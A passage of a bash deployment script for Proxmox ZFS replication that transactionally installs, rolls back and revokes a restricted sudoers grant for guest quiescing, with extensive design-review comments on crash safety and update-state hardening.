# where a mistake in the test would create a real account. It runs BEFORE the
# root check for exactly that reason.
# Grants a delegated PULL account the ability to quiesce guests on this host,
# and nothing else -- see zfs-quiesce-helper.sh for why `sudo qm` is not an
# acceptable substitute. Three pieces, all root-owned:
#
#   /usr/local/sbin/zfs-quiesce-helper   the only command the account may run
#   /etc/zfs-quiesce-allow/<account>     the datasets whose guests it may touch
#   /etc/sudoers.d/zfs-quiesce-<account> the rule, NOPASSWD, no SETENV
#
# The whitelist is written from the SAME dataset list the zfs allow grants above
# are derived from, so the two cannot drift: an account may quiesce exactly the
# guests whose disks it is already allowed to replicate.
#
# NO SETENV, deliberately. The helper lets $ZFS_QUIESCE_ALLOW_DIR override where
# it reads the whitelist so the test suite can run without root; sudo's default
# env_reset is what stops a delegated account using that to point the whitelist
# at a file it controls. Adding SETENV here would hand over exactly that.
# Does any account still hold a whitelist here? Staged and preserved files
# (.zqg-new / .zqg-bak) are not accounts, and counting them would make a run that
# died mid-commit look like a peer whose grant must not be disturbed -- which is
# exactly the wrong conclusion to reach while cleaning up after that run.
# A dotfile cannot be an account either: pc_is_account requires [a-z_] first.
quiesce_allow_dir_empty() {
    local dir="$1" f
    [ -d "$dir" ] || return 0
    for f in "$dir"/*; do
        [ -e "$f" ] || continue
        case "$f" in *.zqg-new|*.zqg-bak) continue ;; esac
        return 1
    done
    return 0
}

install_quiesce_grant() {
    local account="$1" datasets="$2"
    local src="$REPO_DIR/zfs-quiesce-helper.sh"
    local dest="/usr/local/sbin/zfs-quiesce-helper"
    local allow_dir="/etc/zfs-quiesce-allow"
    local allow="$allow_dir/$account"
    local rule="/etc/sudoers.d/zfs-quiesce-$account"

    # TRANSACTIONAL (REV-20260731-008 F2). The old order installed the helper
    # and the whitelist first and only then discovered that sudo was missing or
    # the rule would not validate -- leaving a half-built privileged feature
    # behind on every failure. Half-built is not dangerous here (without the
    # sudoers rule nothing is granted) but it is ambiguous, and ambiguity around
    # privilege is what makes the next person guess.
    #
    # So: dependencies first, then everything staged in temporary files, then
    # one short commit phase, and on ANY failure the host goes back to the state
    # it was in before the run.
    #
    # "Before the run" is the part REV-20260731-009 §2 caught. The first version
    # tracked only CREATION -- it removed destinations that had not existed --
    # which is the whole story on a clean host and half of it on re-enrolment.
    # Rerunning `--join --allow-quiesce` with a changed dataset list or a newer
    # helper OVERWRITES all three destinations, and a failure partway through
    # left a mix of old and new that nothing rolled back. So every destination
    # that already exists is copied aside before the commit phase, and the
    # rollback either puts that copy back or removes what this run created -- and
    # says which of the two it did.
    #
    # `did_*` is set BEFORE each commit, not after: what decides whether a
    # destination needs restoring is "attempted", not "succeeded".
    #
    # CRASH SAFETY (owner request, 2026-07-31; the design REV-20260731-009 §3
    # named as the cleaner alternative). Everything above runs on the failure
    # paths of this function, so it covers a step that FAILS and not a process
    # that DIES -- `kill -9`, OOM, or the power going out ran no rollback at all
    # and left whatever the half-finished `install` had written.
    #
    # Two properties fix that, and neither needs a recovery replay:
    #
    #   1. No destination is ever written in place. Each new file is staged in
    #      ITS OWN destination directory as `<dest>.zqg-new` and then renamed
    #      over the destination. rename(2) is atomic, so every possible instant
    #      of a crash finds a destination holding EITHER the whole old file or
    #      the whole new one -- never a truncated privileged binary or half a
    #      sudoers rule. Staging beside the destination rather than in /tmp is
    #      what makes it a rename instead of a cross-filesystem copy.
    #
    #   2. The commit order makes every intermediate state fail CLOSED. The
    #      active sudoers rule is TURNED OFF first, then the whitelist and the
    #      helper are switched, and the new rule is installed last.
    #
    #      An earlier version of this committed whitelist, helper, rule and
    #      argued the whitelist could go first because it is a "restriction".
    #      That was wrong, and REV-20260731-012 caught it. It is only true on a
    #      FIRST install, where no rule exists yet and nothing is granted until
    #      the last step. On an UPDATE the final rule is already there and stays
    #      active through every rename, so the instant a wider whitelist lands --
    #      a re-enrol that adds a dataset -- the old rule and old helper read it
    #      and the account can freeze the new guests. A crash there leaves
    #      privilege PERMANENTLY widened by a transaction that never finished.
    #      "The narrower of the two lists stays in force" was simply false: what
    #      is in force after that rename is the new list, whatever its width.
    #
    #      Disabling the rule first costs a short window in which the account
    #      cannot quiesce at all. That is the right trade: a job that fails
    #      during an update is visible and retried, a silently widened grant is
    #      neither.
    #
    #      Turning it off is itself a rename -- onto the `.zqg-bak` name, which
    #      sudoers.d ignores -- so the disable is atomic and IS the preservation
    #      step for the rule. That is also why the rule is the one destination
    #      that does not get a hard-linked backup: a rename onto its own hard
    #      link is a no-op by POSIX, so the rule would have stayed live.
    #
    # `.zqg-new` and `.zqg-bak` both contain a dot, which matters more than it
    # looks: sudoers.d IGNORES any file whose name contains a '.' or ends in
    # '~'. That is what makes it safe to stage a sudoers rule inside
    # /etc/sudoers.d itself -- sudo will not read it until it has been renamed
    # onto its dotless final name. `pc_is_account` rejects every character
    # outside [a-z0-9_-], so an account name can never smuggle a dot into the
    # final name and make the real rule invisible the same way.
    local pre_helper=0 pre_allow=0 pre_rule=0 created_dir=0
    local did_helper=0 did_allow=0 did_rule=0
    local installed_sudo=0
    local tmp_allow="" tmp_rule="" visudo_bin=""

    # The rollback copy is a HARD LINK, not a copy: it is the original inode, so
    # it carries the content, owner, mode and every xattr by identity instead of
    # by a copy that could quietly lose one. The rename that replaces the
    # destination only swings the directory entry, so the link keeps pointing at
    # the original bytes. `cp -p` is the fallback for filesystems that refuse it.
    _grant_preserve() {   # <destination>; 1 = it did not exist, 2 = give up
        [ -e "$1" ] || return 1
        rm -f "$1.zqg-bak" 2>/dev/null
        ln "$1" "$1.zqg-bak" 2>/dev/null && return 0
        cp -p "$1" "$1.zqg-bak" 2>/dev/null && return 0
        return 2
    }
    # Restoring is one rename, so the rollback is atomic per file too -- a
    # rollback that is itself interrupted cannot leave a truncated file behind.
    _grant_restore() {   # <destination>
        [ -e "$1.zqg-bak" ] || return 1
        mv -f "$1.zqg-bak" "$1" 2>/dev/null
    }
    # Staged and preserved files are the fingerprint of an interrupted run. They
    # are swept rather than replayed: this function rewrites all three
    # destinations anyway, so "run it again" IS the recovery, and replaying a
    # half-finished intent would be guessing at which half was wanted.
    _grant_sweep() {   # <"quiet"|"report">
        local f found="" parked=""
        for f in "$dest" "$allow" "$rule"; do
            [ -e "$f.zqg-new" ] && { rm -f "$f.zqg-new" && found="$found $f.zqg-new"; }
            if [ -e "$f.zqg-bak" ]; then
                if [ -e "$f" ]; then
                    # The destination is whole, so the backup is spare.
                    rm -f "$f.zqg-bak" && found="$found $f.zqg-bak"
                else
                    # Destination gone, backup present: a run died between
                    # suspending the old file and installing the new one.
                    #
                    # It is LEFT PARKED (REV-20260731-013). An earlier version
                    # renamed it straight back, reasoning that it was the only
                    # copy left and deleting it would lose the grant. Restoring
                    # it is worse: by the time the rule is parked, this run's
                    # predecessor has already committed the new -- possibly
                    # WIDER -- whitelist and helper, so re-arming the old rule
                    # activates it against them. That is the same privilege
                    # widening REV-012 closed, moved out of the commit path and
                    # into recovery, and it would persist if this run then
                    # failed during staging.
                    #
                    # Nothing is lost by parking: the file is still there, under
                    # a name sudoers.d ignores, and the commit below installs a
                    # coherent rule as its LAST step. Interrupted therefore means
                    # disabled, and it stays disabled until a run completes.
                    parked="$parked $f.zqg-bak"
                fi
            fi
        done
        if [ "$1" = report ]; then
            [ -n "$found" ] && warn "a previous grant run for $account was interrupted before it finished -- stale staging removed:$found"
            [ -n "$parked" ] && warn "a previous grant run for $account was interrupted mid-update: the grant is currently DISABLED and its previous content is parked at$parked. It stays disabled until a run completes -- re-arming it now would activate the old rule against the new whitelist. If this run fails, the account keeps no access at all."
        fi
        return 0
    }
    _grant_rollback() {
        local restored="" removed="" lost=""
        # Reverse commit order. The rule goes first because it is the only one
        # of the three that grants anything: until it is gone, or back to its
        # previous content, the account can still reach the helper.
        if [ "$did_rule" -eq 1 ]; then
            if [ "$pre_rule" -eq 1 ]; then
                _grant_restore "$rule" && restored="$restored $rule" || lost="$lost $rule"
            else
                rm -f "$rule" && removed="$removed $rule"
            fi
        fi
        if [ "$did_allow" -eq 1 ]; then
            if [ "$pre_allow" -eq 1 ]; then
                _grant_restore "$allow" && restored="$restored $allow" || lost="$lost $allow"
            else
                rm -f "$allow" && removed="$removed $allow"
            fi
        fi
        [ "$created_dir" -eq 1 ] && rmdir "$allow_dir" 2>/dev/null
        # The helper is judged LAST although it was committed second: whether a
        # helper this run installed may be removed depends on whether any account
        # still holds a whitelist, and this run's own whitelist has to be gone
        # before that question can be answered honestly.
        if [ "$did_helper" -eq 1 ]; then
            if [ "$pre_helper" -eq 1 ]; then
                # Shared by every peer on this host, so the previous copy has to
                # come back even though this run's failure was about a single
                # account: the other relationships never asked for an upgrade.
                _grant_restore "$dest" && restored="$restored $dest" || lost="$lost $dest"
            elif quiesce_allow_dir_empty "$allow_dir"; then
                # Put there by THIS run, and nobody ended up with a grant --
                # otherwise removing it would break relationships this run never
                # touched.
                rm -f "$dest" && removed="$removed $dest"
            else
                warn "$dest was installed by this run and is being left in place: another account still holds a grant. It is inert without a whitelist and a sudoers rule."
            fi
        fi

        [ -n "$restored" ] && warn "rolled back to the previous grant, restored:$restored"
        [ -n "$removed" ]  && warn "rolled back, removed what this run created:$removed"
        [ -n "$lost" ]     && warn "COULD NOT RESTORE:$lost -- this host is left holding content from a FAILED run. Put it right manually before anything relies on the grant."
        # A rule file that does not parse breaks sudo for every user on the host,
        # root included, so the state the rollback left behind is checked rather
        # than assumed.
        if [ "$did_rule" -eq 1 ] && [ -n "$visudo_bin" ]; then
            "$visudo_bin" -c >/dev/null 2>&1 \
                || warn "/etc/sudoers no longer parses cleanly after the rollback -- inspect it NOW with '$visudo_bin -c'"
        fi
        # REV-20260731-009 §5: a package install is a host-level side effect that
        # is deliberately NOT undone, because removing a package automatically is
        # riskier than leaving a standard dependency behind. Leaving it unsaid is
        # what makes the outcome confusing.
        [ "$installed_sudo" -eq 1 ] && warn "the grant was not created. The 'sudo' package was installed by this run and has been left in place."

        [ -n "$tmp_allow" ] && rm -f "$tmp_allow"
        [ -n "$tmp_rule" ]  && rm -f "$tmp_rule"
        _grant_sweep quiet
        return 0
    }

    if [ ! -r "$src" ]; then
        warn "--allow-quiesce given but $src is missing (older checkout?) -- remote quiesce will refuse for $account"
        return 1
    fi

    # ---- 1. dependencies, before anything is created ----
    #
    # sudo is NOT a given on a bare Proxmox host. Found live on pve1 and pve0
    # (2026-07-31): neither `sudo` nor `visudo` existed, so `visudo -cf` returned
    # 127 and the old code read "command not found" as "the rule is invalid" --
    # a correct refusal reached for entirely the wrong reason, with a message
    # that would have sent someone hunting a syntax error that was not there.
    # The helper is reached THROUGH sudo, so this is a hard dependency.
    _find_visudo() {
        local c
        for c in visudo /usr/sbin/visudo /sbin/visudo; do
            if command -v "$c" >/dev/null 2>&1; then visudo_bin="$c"; return 0; fi
        done
        return 1
    }
    if ! _find_visudo; then
        log "sudo is not installed on this host, and --allow-quiesce cannot work without it -- installing it now"
        if ! apt_install_with_fallback sudo; then
            warn "could not install the 'sudo' package -- no quiesce grant was created for $account"
            return 1
        fi
        installed_sudo=1
        _find_visudo || {
            _grant_rollback
            warn "still no visudo after installing sudo -- no quiesce grant was created for $account"
            return 1
        }
    fi
    if ! command -v sudo >/dev/null 2>&1; then
        _grant_rollback
        warn "visudo is present but the sudo binary is not -- the helper would be unreachable, no grant created for $account"
        return 1
    fi

    # ---- 2. stage everything, validate, install nothing yet ----
    tmp_allow=$(mktemp) || { warn "mktemp failed staging the whitelist for $account"; return 1; }

    # MERGE mode reads what is already granted and keeps it. FAIL CLOSED if it
    # cannot: absence from the caller's list is not evidence of obsolescence,
    # and neither is an unreadable file (REV-20260802-028).
    local merged; merged=$(mktemp) || { warn "mktemp failed merging the whitelist for $account"; return 1; }
    if [ "${QUIESCE_MERGE:-0}" -eq 1 ] && [ -e "$allow" ]; then
        if [ ! -r "$allow" ]; then
            rm -f "$merged"
            warn "the existing whitelist $allow cannot be read, so a merge cannot preserve it -- refusing to touch the grant for $account"
            return 1
        fi
        grep -vE '^[[:space:]]*(#|$)' "$allow" >> "$merged" 2>/dev/null || :
    fi
    local ds
    for ds in $datasets; do echo "$ds" >> "$merged"; done

    {
        # Names the FLAG, not a mode: two paths write this file now (--join for
        # a peer, a plain run for this host's own account) and a header that
        # names the wrong one sends the reader to the wrong command.
        echo "# managed by deploy.sh --allow-quiesce, do not edit by hand"
        echo "# guests whose disks live under these datasets may be frozen by '$account'"
        sort -u "$merged"
    } > "$tmp_allow" || { rm -f "$merged"; _grant_rollback; warn "could not stage the whitelist for $account"; return 1; }
    rm -f "$merged"

    tmp_rule=$(mktemp) || { _grant_rollback; warn "mktemp failed staging the sudoers rule"; return 1; }
    printf '%s ALL=(root) NOPASSWD: %s
' "$account" "$dest" > "$tmp_rule"
    # Validated BEFORE it goes near /etc/sudoers.d: a syntactically broken file
    # there breaks sudo for EVERY user on the host, root included.
    if ! "$visudo_bin" -cf "$tmp_rule" >/dev/null 2>&1; then
        _grant_rollback
        warn "the generated sudoers rule for $account did not pass '$visudo_bin -c' -- nothing was installed"
        return 1
    fi

    # ---- 3. the whitelist directory, then stage and preserve ----
    #
    # The directory has to exist before anything can be staged inside it. It is
    # not part of the atomic commit and does not need to be: an empty directory
    # grants nothing.
    if [ ! -d "$allow_dir" ]; then
        created_dir=1
        # created_dir is deliberately NOT reset to 0 on failure (REV-20260731-011).
        # `install -d` creates the directory and THEN applies owner and mode, so it
        # can fail having already made it -- resetting the flag would leave that
        # empty directory behind as the one residue of a run that reported
        # creating nothing. Letting the rollback try is free: `rmdir` refuses a
        # non-empty directory, and this branch only runs when the directory did
        # not exist, so there is nothing of anyone else's in it to lose.
        install -o root -g root -m 0755 -d "$allow_dir" || {
            _grant_rollback
            warn "could not create $allow_dir -- no quiesce grant was created for $account"; return 1
        }
    fi

    # Anything left by a run that died mid-commit goes now, before this one
    # stages over the same names.
    _grant_sweep report

    # Staged with their FINAL owner and mode, so the commit is a rename and
    # nothing else -- no chown or chmod can fail after the first destination has
    # already changed.
    _grant_stage() {   # <source> <mode> <destination>
        install -o root -g root -m "$2" "$1" "$3.zqg-new" && return 0
        _grant_rollback
        warn "could not stage $3.zqg-new -- nothing was replaced, the grant for $account is unchanged"
        return 1
    }
    _grant_stage "$src"       0755 "$dest"  || return 1
    _grant_stage "$tmp_allow" 0644 "$allow" || return 1
    _grant_stage "$tmp_rule"  0440 "$rule"  || return 1

    # The rule is deliberately absent from this loop: its preservation is the
    # disabling rename in the commit phase below, and a hard link here would make
    # that rename a POSIX no-op and leave the grant live.
    local d
    for d in "$dest" "$allow"; do
        _grant_preserve "$d"
        case $? in
            0) case "$d" in "$dest") pre_helper=1 ;; "$allow") pre_allow=1 ;; esac ;;
            2) _grant_rollback
               warn "could not take a rollback copy of $d -- nothing was replaced, the grant for $account is unchanged"
               return 1 ;;
        esac
    done
    [ -e "$rule" ] && pre_rule=1

    # ---- 4. commit ----
    #
    # Renames and nothing else. Every failure that can be caused by disk space,
    # permissions, a bad source or an invalid rule has already happened above,
    # which is what shrinks the window a crash can land in to the gaps between
    # these lines -- and every one of those gaps is a state with LESS privilege
    # than the run started with, by the ordering argued at the top.
    #
    # An update replaces all three destinations unconditionally rather than
    # comparing content first: the helper has to be able to move forward with the
    # repository, and a whitelist rewritten from the same dataset list it always
    # was is a no-op in content even when the bytes are rewritten. What is bounded
    # is the SET of files touched -- these three, and nothing else.

    # Step 0, update path only: switch the live grant OFF before anything it
    # governs changes. On a first install there is no rule yet and this is
    # skipped, which is why a fresh enrolment never sees the outage.
    if [ "$pre_rule" -eq 1 ]; then
        did_rule=1
        if ! mv -f "$rule" "$rule.zqg-bak"; then
            _grant_rollback
            warn "could not suspend the existing rule $rule before updating it -- the grant for $account is unchanged"; return 1
        fi
    fi
    did_allow=1
    if ! mv -f "$allow.zqg-new" "$allow"; then
        _grant_rollback
        warn "could not commit $allow -- no quiesce grant was created for $account"; return 1
    fi
    did_helper=1
    if ! mv -f "$dest.zqg-new" "$dest"; then
        _grant_rollback
        warn "could not commit $dest -- no quiesce grant was created for $account"; return 1
    fi
    did_rule=1
    if ! mv -f "$rule.zqg-new" "$rule"; then
        _grant_rollback
        warn "could not commit $rule -- no quiesce grant was created for $account"; return 1
    fi
    rm -f "$tmp_allow" "$tmp_rule"; tmp_allow=""; tmp_rule=""
    _grant_sweep quiet

    if [ "$pre_rule" -eq 1 ] || [ "$pre_allow" -eq 1 ]; then
        log "updated the guest quiesce grant for $account (helper $dest, whitelist $allow, rule $rule)"
    else
        log "granted guest quiesce to $account (helper $dest, whitelist $allow, rule $rule)"
    fi
    return 0
}

# The other half of install_quiesce_grant (REV-20260731-007 §3.7): a removed
# backup relationship must not silently leave privileged artifacts behind, and
# an admin should not have to know which of them are shared.
#
# Per-account (removed): the whitelist and the sudoers rule. Together they are
# the whole grant -- without them the helper refuses this account with rc=4.
# Shared (kept, and SAID so): /usr/local/sbin/zfs-quiesce-helper is one file for
# every peer on this host. Removing it would silently break the other
# relationships, so it stays and the operator is told it stays.
# The failure half of the quiesce update inside --commit-scope (REV-20260920-145).
# Separate function because both branches need it and because what it does is a
# decision, not a message: the replication grant has already been narrowed, the
# transactional installer has already put the OLD whitelist back, so the ONLY
# coherent states left are "no freeze permission" or "undo the revoke". This
# takes the first: a freeze permission wider than the replication permission is
# the exact drift the caller exists to prevent. It never returns.
quiesce_update_failed() {   # <account> <label> -- exits nonzero, writing nothing durable
    local account="$1" label="$2"
    warn "the guest quiesce whitelist for $account could NOT be updated to this scope."
    warn "The replication grant was already narrowed, and the failed update left the PREVIOUS (wider) whitelist in place -- that account could freeze guests on datasets it may no longer replicate."
    if revoke_quiesce_grant "$account"; then
        warn "So the freeze permission was taken away entirely. Restore it with: deploy.sh --commit-scope=$label --allow-quiesce"
    else
        warn "AND it could not be taken away either. Do it manually NOW: deploy.sh --revoke-quiesce=$account"
    fi
    die "commit-scope did NOT complete for '$label': nothing durable was written (no new scope hash, no new PEER_JOIN_GRANTED_DATASETS), so the previous record still describes what is granted and re-running this same command retries safely."
}

# K6 (lab campaign, 2026-10-06): --leave's `userdel -r` failed with "user ... is
# currently used by process N" right after the relationship's last SSH session
# -- the tail of that session, or the account's `systemd --user`, which Debian
# keeps for a few seconds after logout. delete-relation stopped safely on it
# (REV-144) and a re-run passed, so every removal could need a second run.
# `passwd -l` before it does not help: it locks the password, not key logins.
#
# So, before userdel: EXPIRE the account (sshd with PAM -- the Debian/Proxmox
# default -- then refuses a new login, key or not, while we wait), end its login
# sessions where loginctl exists, then TERM and finally KILL what is left --
# bounded, about ten seconds. The source account only serves the collector's
# SSH; delete-relation removes the collector's jobs (step 1, remove-client)
# before it calls --leave (step 2), so nothing it runs is still wanted.
leave_end_account_processes() {   # <account> -> 0 when nothing of it is left running
    local a="$1" i
    usermod -e 1 "$a" >/dev/null 2>&1 || true
    pgrep -u "$a" >/dev/null 2>&1 || return 0
    log "leave: '$a' still has processes ($(pgrep -u "$a" | tr '\n' ' ')) -- ending them before userdel"
    if command -v loginctl >/dev/null 2>&1; then
        loginctl terminate-user "$a" >/dev/null 2>&1 || true
    fi
    for i in 1 2 3 4 5 6 7 8 9 10; do
        pgrep -u "$a" >/dev/null 2>&1 || return 0
        if [ "$i" -le 3 ]; then
            pkill -TERM -u "$a" >/dev/null 2>&1 || true
        else
            pkill -KILL -u "$a" >/dev/null 2>&1 || true
        fi
        sleep 1
    done
    ! pgrep -u "$a" >/dev/null 2>&1
}

#
# Returns nonzero when a file of the grant EXISTED and is still there
# (REV-20260920-145 follow-up). The first version counted only successes, so two
# failed removals left removed=0 and fell into "nothing to revoke", rc=0 -- with
# both files standing. quiesce_update_failed() and --revoke-quiesce both decide
# on this status, so "could not remove" must never read as "nothing was there".
revoke_quiesce_grant() {
    local account="$1" removed=0 stuck=0
    local allow="/etc/zfs-quiesce-allow/$account"
    local rule="/etc/sudoers.d/zfs-quiesce-$account"

    if [ -e "$allow" ]; then
        if rm -f "$allow" && [ ! -e "$allow" ]; then
            log "removed the quiesce whitelist $allow"; removed=1
        else
            warn "could not remove $allow -- $account may still be able to quiesce guests here"; stuck=1
        fi
    fi
    if [ -e "$rule" ]; then
        if rm -f "$rule" && [ ! -e "$rule" ]; then
            log "removed the sudoers rule $rule"; removed=1
        else
            warn "could not remove $rule -- $account may still reach the helper through sudo"; stuck=1
        fi
    fi

    if [ "$removed" -eq 0 ] && [ "$stuck" -eq 0 ]; then
        log "no quiesce grant found for '$account' on this host -- nothing to revoke"
        return 0
    fi
    if [ "$removed" -eq 0 ]; then
        warn "the quiesce grant for '$account' is still in place -- remove the files named above manually"
        return 1
    fi

    # A leftover broken rule would break sudo for everyone, so confirm the
    # directory still parses after the removal rather than assuming it does.
    local vb=""
    for c in visudo /usr/sbin/visudo /sbin/visudo; do
        command -v "$c" >/dev/null 2>&1 && { vb="$c"; break; }
    done
    if [ -n "$vb" ] && ! "$vb" -c >/dev/null 2>&1; then
        warn "/etc/sudoers no longer parses cleanly after removing $rule -- inspect it NOW with '$vb -c'"
    fi

    if [ -x /usr/local/sbin/zfs-quiesce-helper ]; then
        log "/usr/local/sbin/zfs-quiesce-helper stays: it is SHARED by every peer on this host, and removing it would break the others. Without a whitelist and a sudoers rule it refuses '$account' anyway."
        if [ -d /etc/zfs-quiesce-allow ] && quiesce_allow_dir_empty /etc/zfs-quiesce-allow; then
            log "no account on this host has a quiesce grant any more -- remove the helper manually if you want it gone: rm -f /usr/local/sbin/zfs-quiesce-helper"
        fi
    fi
    # One half removed, the other stuck: the helper already refuses this account
    # (it needs both), but a file of the grant is still on disk -- say so in rc.
    return "$stuck"
}

if [ "$JOIN_CHECK" -eq 1 ]; then
    do_join_check
    exit $?
fi

# Same reasoning as JOIN_CHECK above: the file-format half of --commit-scope
# needs no root and no `zfs`, so it runs before the root check and is what
# test/scope drives for the refusal paths.
if [ "$COMMIT_SCOPE_CHECK" -eq 1 ]; then
    do_commit_scope_check "$COMMIT_SCOPE_LABEL"
    echo "scope file OK: $COMMIT_SCOPE_SFILE"
    printf '  %-12s %s\n' "account" "$COMMIT_SCOPE_ACCOUNT"
    for scope_root_shown in "${SCOPE_ROOTS[@]}"; do
        printf '  %-12s %s (parent=%s children=%s)\n' "root" "$scope_root_shown" \
            "${SCOPE_PARENT[$scope_root_shown]}" "${SCOPE_CHILDREN[$scope_root_shown]}"
    done
    exit 0
fi

# Same reasoning: the manifest/path half of --draft-scope needs no root and
# no `zfs`, so a malformed manifest or an already-existing scope file is
# refused before any inventory work is even attempted.
if [ "$DRAFT_SCOPE_CHECK" -eq 1 ]; then
    do_draft_scope_check "$DRAFT_SCOPE_LABEL"
    echo "draft-scope OK: would write $DRAFT_SCOPE_SFILE"
    printf '  %-12s %s\n' "account" "$DRAFT_SCOPE_ACCOUNT"
    exit 0
fi

# Stands alone on purpose: the grant lives on the SOURCE host, which is the
# --join side, and that side has no pairing manifest describing the initiator.
# So teardown cannot be inferred from one -- it is named explicitly.
if [ -n "$REVOKE_QUIESCE_ACCOUNT" ]; then
    pc_is_account "$REVOKE_QUIESCE_ACCOUNT" \
        || die "--revoke-quiesce: '$REVOKE_QUIESCE_ACCOUNT' is not a valid account name"
    revoke_quiesce_grant "$REVOKE_QUIESCE_ACCOUNT"
    exit $?
fi

# --join's PREFLIGHT, hoisted here on purpose. do_join itself validated before
# its own mutations, but it is dispatched only after Phases 1-7 -- package
# installation, the checkout update, cron changes. So a hostile package still
# provoked all of those before anything looked at it, which is not what "no
# persistent change before validation" means. Validate first, keep the result,
# and let do_join use it later instead of parsing a second, independent copy.
if [ "$JOIN_MODE" -eq 1 ]; then
    [ -n "$JOIN_PACKAGE" ] || die "--join needs a package path"
    printf -v JOIN_RERUN_COMMAND './deploy.sh --join=%q' "$JOIN_PACKAGE"
    JOIN_RERUN_NEEDED=1
    trap deploy_exit_cleanup EXIT
    prepare_package "$JOIN_PACKAGE"
    log "package preflight OK (sha256 ${PKG_SHA256:-?}) -- continuing with deployment phases"
fi

# ============================================================================
# Self-update: the hourly pull, a rollback that STAYS rolled back, and an
# explicit way to resume.
#
# REV-20260729-003 F1. The previous version was one cron line:
#
#     git rev-parse HEAD > last-known-good; git pull --ff-only origin main
#
# which recorded the CURRENT revision every hour whether anything changed or
# not. So an hour after a bad update the recorded "rollback point" was the bad
# revision itself, and a `git reset --hard` was undone by the next hourly pull
# sixty minutes later. The file was also called last-known-good while nothing
# established that anything was good.
#
# Renamed to what it is (the previous revision), written ONLY on a real change,
# and rollback now leaves a hold that stops the next run from undoing it.
#
# REV-20260729-004 F1/F2/F3 (verification of the above): the reviewer found
# three problems with that first pass, all fixed here:
#
#  F1 -- the state dir defaulted to $ALERT_SHARED_DIR, which Phase 4 makes
#        2775 root:zfsalert ON PURPOSE so a delegated backup account can queue
#        alert data. Group-write on the DIRECTORY also let that account
#        remove/replace previous-revision or update-hold -- i.e. undo an
#        administrator's rollback, or swap a state file for a symlink before
#        root next wrote it. A backup account has no business deciding what
#        root's next `git reset --hard` targets. Moved to a root-private
#        directory under /root (already 0700, same reasoning Phase 4 already
#        uses to keep notify-fail's own scripts out of that account's reach),
#        and every access now refuses a symlinked directory or state file
#        instead of following it.
#  F2 -- every state write used to be an unchecked `>` redirect under
#        `set -uo pipefail` (not `set -e`): a write failure was silently
#        ignored and the caller kept going as if it had succeeded. All state
#        transitions below are checked, and a write that cannot be trusted
#        stops the operation rather than reporting success on top of it.
#  F3 -- `--self-update` ran `merge --ff-only` without ever asking whether the
#        worktree was clean. `--ff-only` happily keeps a local modification in
#        a file the incoming commits never touched, so the host would then run
#        a mix of reviewed code and unreviewed local edits, as root. Checked
#        explicitly now, before any state is touched.
#
# REV-20260730-001 (review of the above): the reviewer found that all of this
# still lived inside $REPO_DIR/deploy.sh -- the exact tree `--rollback` resets
# with `git reset --hard`. Rolling back from a post-fix revision to a pre-fix
# one checked out the OLD deploy.sh, which knew nothing about the hold (or
# looked for it at the old F1 location), so the very next hourly cron tick
# undid the rollback within the hour. Reproduced live on all 4 hosts.
#
#  F1 -- fixed by moving the enforcement OUTSIDE the git tree: update-control.sh
#        (repo root) is deployed by Phase 5 (auto-pull) into $UPDATE_STATE_DIR, which is
#        root-private and never touched by `git reset --hard $REPO_DIR`. Once
#        deployed, the hourly cron line and the dispatch just below both exec
#        that copy instead of running the logic built into whatever $REPO_DIR
#        happens to be. The functions below remain ONLY as the bootstrap
#        fallback for a host that has never successfully deployed the wrapper
#        yet (first-ever run, or the wrapper was removed by hand).
#  F2 -- several branches used to just `warn` when a hold write itself failed,
#        leaving the hourly cron entry able to keep retrying. `emergency_disable`
#        (defined once, here and in update-control.sh) escalates: try the hold
#        file, then removing exec permission on the invoked script, then
#        removing its own cron line -- so a write failure cannot silently leave
#        automatic updates enabled.
# ============================================================================
UPDATE_STATE_DIR="${UPDATE_STATE_DIR:-/root/.zfs-snapshot-all-update-state}"
PREV_REV_FILE="$UPDATE_STATE_DIR/previous-revision"
UPDATE_HOLD_FILE="$UPDATE_STATE_DIR/update-hold"
GRANT_DATASETS_FILE="$UPDATE_STATE_DIR/grant-datasets"
APPLIED_REV_FILE="$UPDATE_STATE_DIR/applied-revision"
CRON_REFRESH_PENDING="$UPDATE_STATE_DIR/cron-refresh-pending"
CRON_REFRESH_REV="$UPDATE_STATE_DIR/cron-refresh-rev"   # REV-20261213-B14: see update-control.sh

# Fails closed: a symlinked or group/world-writable state directory is treated
# as untrustworthy and stops the caller rather than being used anyway. Every
# do_* function below calls this before touching $PREV_REV_FILE/$UPDATE_HOLD_FILE.
ensure_update_state_dir() {
    if [ -L "$UPDATE_STATE_DIR" ]; then
        warn "$UPDATE_STATE_DIR is a symlink -- refusing to follow it. Remove it manually and re-run: ls -la $UPDATE_STATE_DIR"
        return 1
    fi
    if [ -e "$UPDATE_STATE_DIR" ] && [ ! -d "$UPDATE_STATE_DIR" ]; then
        warn "$UPDATE_STATE_DIR exists and is not a directory -- refusing to use it."
        return 1
    fi
    if [ ! -e "$UPDATE_STATE_DIR" ]; then
        mkdir -m 0700 -p "$UPDATE_STATE_DIR" || { warn "mkdir -p $UPDATE_STATE_DIR failed"; return 1; }
    fi
    local _mode
    _mode=$(stat -c '%a' "$UPDATE_STATE_DIR" 2>/dev/null) || { warn "cannot stat $UPDATE_STATE_DIR"; return 1; }
    # Bitwise, not glob-on-the-last-digit: 0022 isolates group-write(0020) and
    # other-write(0002) regardless of an extra setuid/setgid/sticky leading
    # digit in $_mode (e.g. a stray 2775 must still be caught).
    if [ $(( 0${_mode} & 0022 )) -ne 0 ]; then
        warn "$UPDATE_STATE_DIR is group- or world-writable (mode $_mode) -- refusing to trust it as update-control state. Fix: chmod 0700 $UPDATE_STATE_DIR"
        return 1
    fi
    return 0
}

# Atomic and symlink-hostile: `printf ... > "$dst"` opens $dst by name, which
# FOLLOWS a symlink there and writes through it -- exactly the swap a
# delegated account could set up (F1). `rename(2)`, which `mv` uses, replaces
# the directory ENTRY instead, so writing into a private tmpfile first and
# renaming it over $dst is safe even if $dst is currently a symlink: the
# rename clobbers the link itself, never the link's target.
# A FAILED PULL IS NOT A DIAGNOSIS, and this used to print one.
#
# Both pull sites died with "local repo has diverged, resolve manually" on ANY
# non-zero exit from `git pull --ff-only`. Divergence is one cause among
# several, and it was never checked: measured on pve10 2026-09-04, a transient
# network blip to GitHub produced that line on a checkout that was exactly at
# origin/main, clean, with nothing of its own -- and the same pull succeeded a
# minute later. The operator is then sent hunting for a divergence that does
# not exist, which is the expensive kind of wrong message: it is confident.
#
# So: look before naming a cause. The three cases are cheap to tell apart and
# each needs a different move. Anything else stays honestly unnamed.
#
# $2 is the account for the delegated checkout, empty for root's -- the reads
# have to happen as whoever owns the repo, or git refuses on dubious ownership.
